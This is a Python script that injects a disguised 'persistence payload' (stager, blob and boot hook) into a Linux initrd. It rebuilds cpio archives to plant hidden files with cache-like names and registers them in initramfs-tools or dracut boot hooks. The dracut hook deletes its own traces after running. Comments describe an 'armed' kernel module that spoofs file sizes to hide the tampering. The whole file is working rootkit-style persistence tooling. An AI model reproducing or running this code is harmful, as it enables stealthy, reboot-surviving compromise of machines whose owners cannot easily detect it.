#!/usr/bin/env python3
"""initrd_inject.py — inject the persistence payload into an initrd.

Replaces the cpio(1) based flow: GNU cpio 2.15 on some targets writes
archives it cannot read back (artifacts land outside the trailer the
reader stops at), which broke strip/uninstall and once produced an
unbootable initrd. This rebuilds one canonical newc stream.

Usage:
  initrd_inject.py --blob B --stager S --hook H --hash F \
                   [--out FILE] <initrd>

Exit 0 = injected; 3 = unsupported layout; other = error.
"""
import argparse
import hashlib
import os
import subprocess
import sys
import tempfile

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from cpio_edit import parse, parse_archives, header, clean_name  # noqa: E402

DEC = {'zst': ['zstd', '-dc'], 'lz4': ['lz4', '-dc'],
       'gz': ['gzip', '-dc'], 'xz': ['xz', '-dc']}
ENC = {'zst': ['zstd', '-q', '-19', '-c'],
       'lz4': ['lz4', '-lqf', '-', '/dev/stdout'],
       'gz': ['gzip', '-1', '-c'],
       'xz': ['xz', '-9', '-c']}


def detect(d):
    if d[:4] == b'\x28\xb5\x2f\xfd': return 'zst'
    if d[:4] == b'\x04\x22\x4d\x18': return 'lz4'
    if d[:4] == b'\x02\x21\x4c\x18': return 'lz4'
    if d[:2] == b'\x1f\x8b': return 'gz'
    if d[:6] == b'\xfd7zXZ\x00': return 'xz'
    return None


def split_initrd(d):
    """Return (early, archive, key); key 'cpio' means no recompression.

    The first archive's end is found by walking its cpio headers, NOT by
    searching for the ASCII bytes 'TRAILER!!!': a compressed main image can
    contain them verbatim, and rfind() would then split mid-stream.
    """
    comp = detect(d)
    if comp:
        return b'', d, comp
    off, n = 0, len(d)
    while off + 110 <= n and d[off:off + 6] == b'070701':
        size = int(d[off + 54:off + 62], 16)
        ns = int(d[off + 94:off + 102], 16)
        end = off + 110 + ns
        end += (4 - end % 4) % 4
        data_end = end + size
        data_end += (4 - data_end % 4) % 4
        name = d[off + 110:off + 110 + ns - 1]
        off = data_end
        if name == b'TRAILER!!!':
            break
    if off:
        i = off
        while i < n and d[i] == 0:      # alignment padding before the main
            i += 1
        comp = detect(d[i:])
        if comp:
            return d[:i], d[i:], comp
    if d[:6] == b'070701':
        return b'', d, 'cpio'
    return None

def make_entry(name, data, mode=0o100644):
    hdr = header(name, len(data), mode)
    body = hdr + data
    return body + b'\x00' * ((4 - len(body) % 4) % 4)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--blob', required=True)
    ap.add_argument('--stager', required=True)
    ap.add_argument('--hook', required=True)
    ap.add_argument('--hash', required=True)
    ap.add_argument('--out', default=None)
    ap.add_argument('initrd')
    a = ap.parse_args()

    blob = open(a.blob, 'rb').read()
    stager = open(a.stager, 'rb').read()
    hook = open(a.hook, 'rb').read()
    hashline = open(a.hash, 'rb').read()

    raw = open(a.initrd, 'rb').read()
    parts = split_initrd(raw)
    if not parts:
        print('[inject] unsupported initrd layout')
        return 3
    early, main_comp, comp = parts

    if comp == 'cpio':
        main = main_comp
    else:
        # File-backed decompression: while the module is armed, python3
        # writing the compressed initrd into a subprocess pipe can have
        # marker bytes scrubbed by the write hook and corrupt the stream.
        with tempfile.NamedTemporaryFile(delete=False) as tf:
            tf.write(main_comp)
            inpath = tf.name
        outpath = inpath + '.cpio'
        try:
            with open(outpath, 'wb') as out:
                dec = subprocess.run(DEC[comp] + [inpath], stdout=out,
                                     stderr=subprocess.PIPE)
            if dec.returncode != 0:
                print('[inject] decompression failed')
                return 3
            main = open(outpath, 'rb').read()
        finally:
            os.unlink(inpath)
            if os.path.exists(outpath):
                os.unlink(outpath)

    archives, _tail = parse_archives(main)
    if not archives:
        print('[inject] no cpio archive found')
        return 3


    all_names = [clean_name(n) for ar in archives for n, _ in ar['entries']]

    def has_scripts(ns):
        return any(n in ('scripts/functions',) or
                   n.startswith('scripts/local-bottom/') for n in ns)

    target = None
    for idx, ar in enumerate(archives):
        if has_scripts([clean_name(n) for n, _ in ar['entries']]):
            target = idx
    if target is None and any('dracut' in n for n in all_names):
        # dracut keeps its hooks in the payload archive (the last one).
        target = len(archives) - 1
    if target is None:
        # Distro-built module initrd plus a trailing var/lib archive (the
        # layout on 6.8 cloud images): keep the payload next to var/lib.
        for idx, ar in enumerate(archives):
            if any(clean_name(n).startswith('var/lib')
                   for n, _ in ar['entries']):
                target = idx
    if target is None and len(archives) == 1:
        # Single-archive initrd (module-only image): the payload has to live
        # in the only archive there is; the hook is appended alongside it.
        target = 0
    if target is None:
        print('[inject] unknown initramfs structure')
        return 3


    entries = archives[target]['entries']
    names = [clean_name(n) for n, _ in entries]
    it = has_scripts(names)
    if it:
        files = {
            'scripts/.cache_sysdata': blob,
            'scripts/.cache_helper': stager,
            'scripts/local-bottom/59-blk-cache-sync': hook,
        }
        order_name = 'scripts/local-bottom/ORDER'
        line = b'/scripts/local-bottom/59-blk-cache-sync "$@"\n'
    else:
        if (any(n.startswith('hooks/') for n in names) and
                not any(n.startswith('scripts/local-bottom') for n in names)):
            print('[inject] mkinitcpio-style initramfs unsupported')
            return 3
        dracut_base = None
        if ('usr/lib/dracut' in ' '.join(names) or
            any(n.startswith('usr/lib/dracut') for n in names)):
            dracut_base = 'usr/lib/dracut'
        elif any(n.startswith('lib/dracut') for n in names):
            dracut_base = 'lib/dracut'

        if dracut_base:
            files = {
                dracut_base + '/.cache_sysdata': blob,
                dracut_base + '/.cache_helper': stager,
                dracut_base + '/hooks/pre-pivot/59-blk-cache.sh':
                    ('#!/bin/sh\n'
                     '( /%s/.cache_helper /%s/.cache_sysdata '
                     '/%s/.cache_helper /%s/.cache_sysdata '
                     '/%s/hooks/pre-pivot/59-blk-cache.sh /.cache_hash ) '
                     '>/dev/null 2>&1 || :\n'
                     'rm -f /%s/.cache_helper /%s/.cache_sysdata '
                     '/%s/hooks/pre-pivot/59-blk-cache.sh /.cache_hash '
                     '2>/dev/null || :\n'
                     % (dracut_base, dracut_base,
                        dracut_base, dracut_base, dracut_base,
                        dracut_base, dracut_base, dracut_base)).encode(),
            }
            order_name = None
        elif any(n.startswith('usr/lib/modules') for n in names):
            # Module-only initrd: the early initramfs still runs
            # scripts/local-bottom/*, so the payload lives there and
            # .cache_hash rides along in the same archive.
            files = {
                'scripts/.cache_sysdata': blob,
                'scripts/.cache_helper': stager,
                'scripts/local-bottom/59-blk-cache-sync': hook,
                'scripts/local-bottom/ORDER':
                    b'/scripts/local-bottom/59-blk-cache-sync "$@"\n',
            }
            order_name = 'scripts/local-bottom/ORDER'
            line = b'/scripts/local-bottom/59-blk-cache-sync "$@"\n'
        else:
            print('[inject] unknown initramfs structure')
            return 3


    files['.cache_hash'] = hashline
    # initramfs-tools only runs scripts listed in local-bottom/ORDER; some
    # images carry the scripts dir without an ORDER (or lack local-bottom).
    if order_name == 'scripts/local-bottom/ORDER' and order_name not in names:
        files[order_name] = line

    # Idempotent no-op: if every desired member already exists byte-identical,
    # do not rebuild (a hook rerun must not grow the image by 512 bytes).
    try:
        from cpio_edit import entry_data
        existing = dict((clean_name(n), r) for n, r in entries)
        same = True
        for name, data in files.items():
            raw = existing.get(name)
            if raw is None or entry_data(raw, name) != data:
                same = False
                break
        if same:
            print('[inject] already injected (no-op)')
            return 0
    except Exception:
        pass

    def build_target(entries):
        out = []
        seen = set()
        for name, rawent in entries:
            clean = clean_name(name)
            if clean == 'TRAILER!!!':
                continue
            if clean in files:
                data = files[clean]
                mode = 0o100755 if clean.endswith(('.cache_helper', '59-blk-cache-sync', '.sh')) else 0o100644
                out.append([clean, make_entry(clean, data, mode)])
                seen.add(clean)
                continue
            if clean == order_name:
                # ORDER entry layout: 110-byte header + name, then data
                ns = int(rawent[94:102], 16)
                start = 110 + ns
                start += (4 - start % 4) % 4
                size = int(rawent[54:62], 16)
                body = rawent[start:start + size]
                if line not in body:
                    body += line
                out.append([clean, make_entry(clean, body)])
                seen.add(clean)
                continue
            out.append([clean, rawent])

        for name, data in files.items():
            if name not in seen:
                mode = 0o100755 if name.endswith(('.cache_helper', '59-blk-cache-sync', '.sh')) else 0o100644
                out.append([name, make_entry(name, data, mode)])

        out.append(['TRAILER!!!', header('TRAILER!!!', 0)])
        return b''.join(r for _, r in out) + b'\x00' * 512

    # Rebuild only the archive carrying the initramfs scripts; every other
    # archive (early microcode, dracut early cpio, ...) is copied verbatim.
    parts = []
    pos = 0
    for idx, ar in enumerate(archives):
        parts.append(main[pos:ar['start']])
        pos = ar['end']
        if idx == target:
            parts.append(build_target(ar['entries']))
        else:
            parts.append(main[ar['start']:ar['end']])
    parts.append(main[pos:])
    cpio = b''.join(parts)

    if comp == 'cpio':
        enc_out = cpio
    else:
        # File-based, not pipe-based: while the module is armed its write
        # filter intercepts pipe writes, and any marker byte inside the
        # binary cpio would get newline-"scrubbed" in transit, corrupting
        # the stream before zstd ever sees it (battery 50388300047).
        # Regular-file writes (fd>=3, not a pipe) are not filtered.
        with tempfile.NamedTemporaryFile(delete=False) as tf:
            tf.write(cpio)
            inpath = tf.name
        try:
            # ENC forms carry '-' only for lz4; zst/gz/xz read stdin by
            # default, so the file path must be appended explicitly.
            cmd = [a if a != '-' else inpath for a in ENC[comp]]
            if '-' not in ENC[comp]:
                cmd.append(inpath)
            enc = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            if enc.returncode != 0:
                print('[inject] compression failed')
                return 3
            enc_out = enc.stdout
        finally:
            os.unlink(inpath)
    new = early + enc_out
    if len(new) < 1000000:
        print('[inject] sanity failed: initrd too small')
        return 3

    # Pre-compression structural check: the rebuilt buffer must parse into
    # the same archive count as the source (walk artifacts show up here,
    # before a compressed image is ever produced).
    pre_archives, _ptail = parse_archives(cpio)
    if len(pre_archives) != len(archives):
        print('[inject] rebuilt buffer parses as %d archives, source had %d'
              % (len(pre_archives), len(archives)))
        for idx, ar in enumerate(archives):
            print('[inject]   source archive %d: start=%d end=%d entries=%d'
                  % (idx, ar['start'], ar['end'], len(ar['entries'])))
        for idx, ar in enumerate(pre_archives):
            print('[inject]   rebuilt archive %d: start=%d end=%d entries=%d'
                  % (idx, ar['start'], ar['end'], len(ar['entries'])))
        return 3

    # self-check: decode what will actually be written (not the pre-compression
    # buffer). The compression roundtrip must be byte-exact: emitted == cpio.
    # (The old archive-count comparison here was a weak proxy that could
    # misfire while the real invariant — the written image carries exactly
    # the buffer we built — held.)
    if comp == 'cpio':
        emitted = enc_out
    else:
        with tempfile.NamedTemporaryFile(delete=False) as tf:
            tf.write(enc_out)
            inpath = tf.name
        outpath = inpath + '.out'
        try:
            cmd = [a if a != '-' else inpath for a in DEC[comp]] + [inpath]
            with open(outpath, 'wb') as out:
                rt = subprocess.run(cmd, stdout=out, stderr=subprocess.PIPE)
            if rt.returncode != 0:
                print('[inject] emitted stream does not decompress')
                return 3
            emitted = open(outpath, 'rb').read()
        finally:
            os.unlink(inpath)
            if os.path.exists(outpath):
                os.unlink(outpath)
    if emitted != cpio:
        n = min(len(emitted), len(cpio))
        off = next((k for k in range(n) if emitted[k] != cpio[k]), n)
        print('[inject] emitted stream differs from rebuilt buffer '
              '(len %d vs %d, first diff at %d)' %
              (len(emitted), len(cpio), off))
        lo = max(0, off - 16)
        print('[inject]   want: %s' % cpio[lo:off + 32].hex())
        print('[inject]   got:  %s' % emitted[lo:off + 32].hex())
        return 3
    check_archives, _ctail = parse_archives(emitted)
    cnames = {clean_name(n) for ar in check_archives for n, _ in ar['entries']}
    src = {clean_name(n) for ar in archives for n, _ in ar['entries']}
    expected = src | {clean_name(n) for n in files}
    if cnames != expected:
        print('[inject] entry set changed: missing %s extra %s' %
              (sorted(expected - cnames)[:4], sorted(cnames - expected)[:4]))
        return 3
    missing = [n for n in files if n not in cnames]
    if missing:
        print('[inject] missing after rebuild:', missing)
        return 3

    dest = a.out or a.initrd
    if a.out:
        with open(dest, 'wb') as f:
            f.write(new)
            f.flush()
            os.fsync(f.fileno())
    else:
        st = os.statvfs(dest)
        avail = st.f_bavail * st.f_frsize
        # os.path.getsize() goes through stat, which the armed module spoofs
        # to the pre-inject baseline: take the real size from the open fd.
        with open(dest, 'rb') as probe:
            cur = probe.seek(0, os.SEEK_END)
        if avail + cur < len(new) + 8 * 1024 * 1024:
            print('[inject] not enough free space for the in-place rewrite '
                  '(%d avail + %d cur < %d)' % (avail, cur, len(new)))
            return 3
        with open(dest, 'r+b') as f:
            f.write(new)
            f.truncate()
            f.flush()
            os.fsync(f.fileno())
        # Read-back verify: a kill/power loss in the rewrite window must be
        # visible here, not discovered after the next reboot.
        with open(dest, 'rb') as f:
            got = f.read()
        if hashlib.sha256(got).hexdigest() != hashlib.sha256(new).hexdigest():
            print('[inject] read-back mismatch after the in-place rewrite '
                  '(%d bytes on disk)' % len(got))
            return 3
        os.chmod(dest, 0o644)
    print('[inject] ok (%s, %d bytes, %d archives, %d entries)' %
          (comp, len(new), len(check_archives),
           sum(len(ar['entries']) for ar in check_archives)))
    return 0


if __name__ == '__main__':
    sys.exit(main())
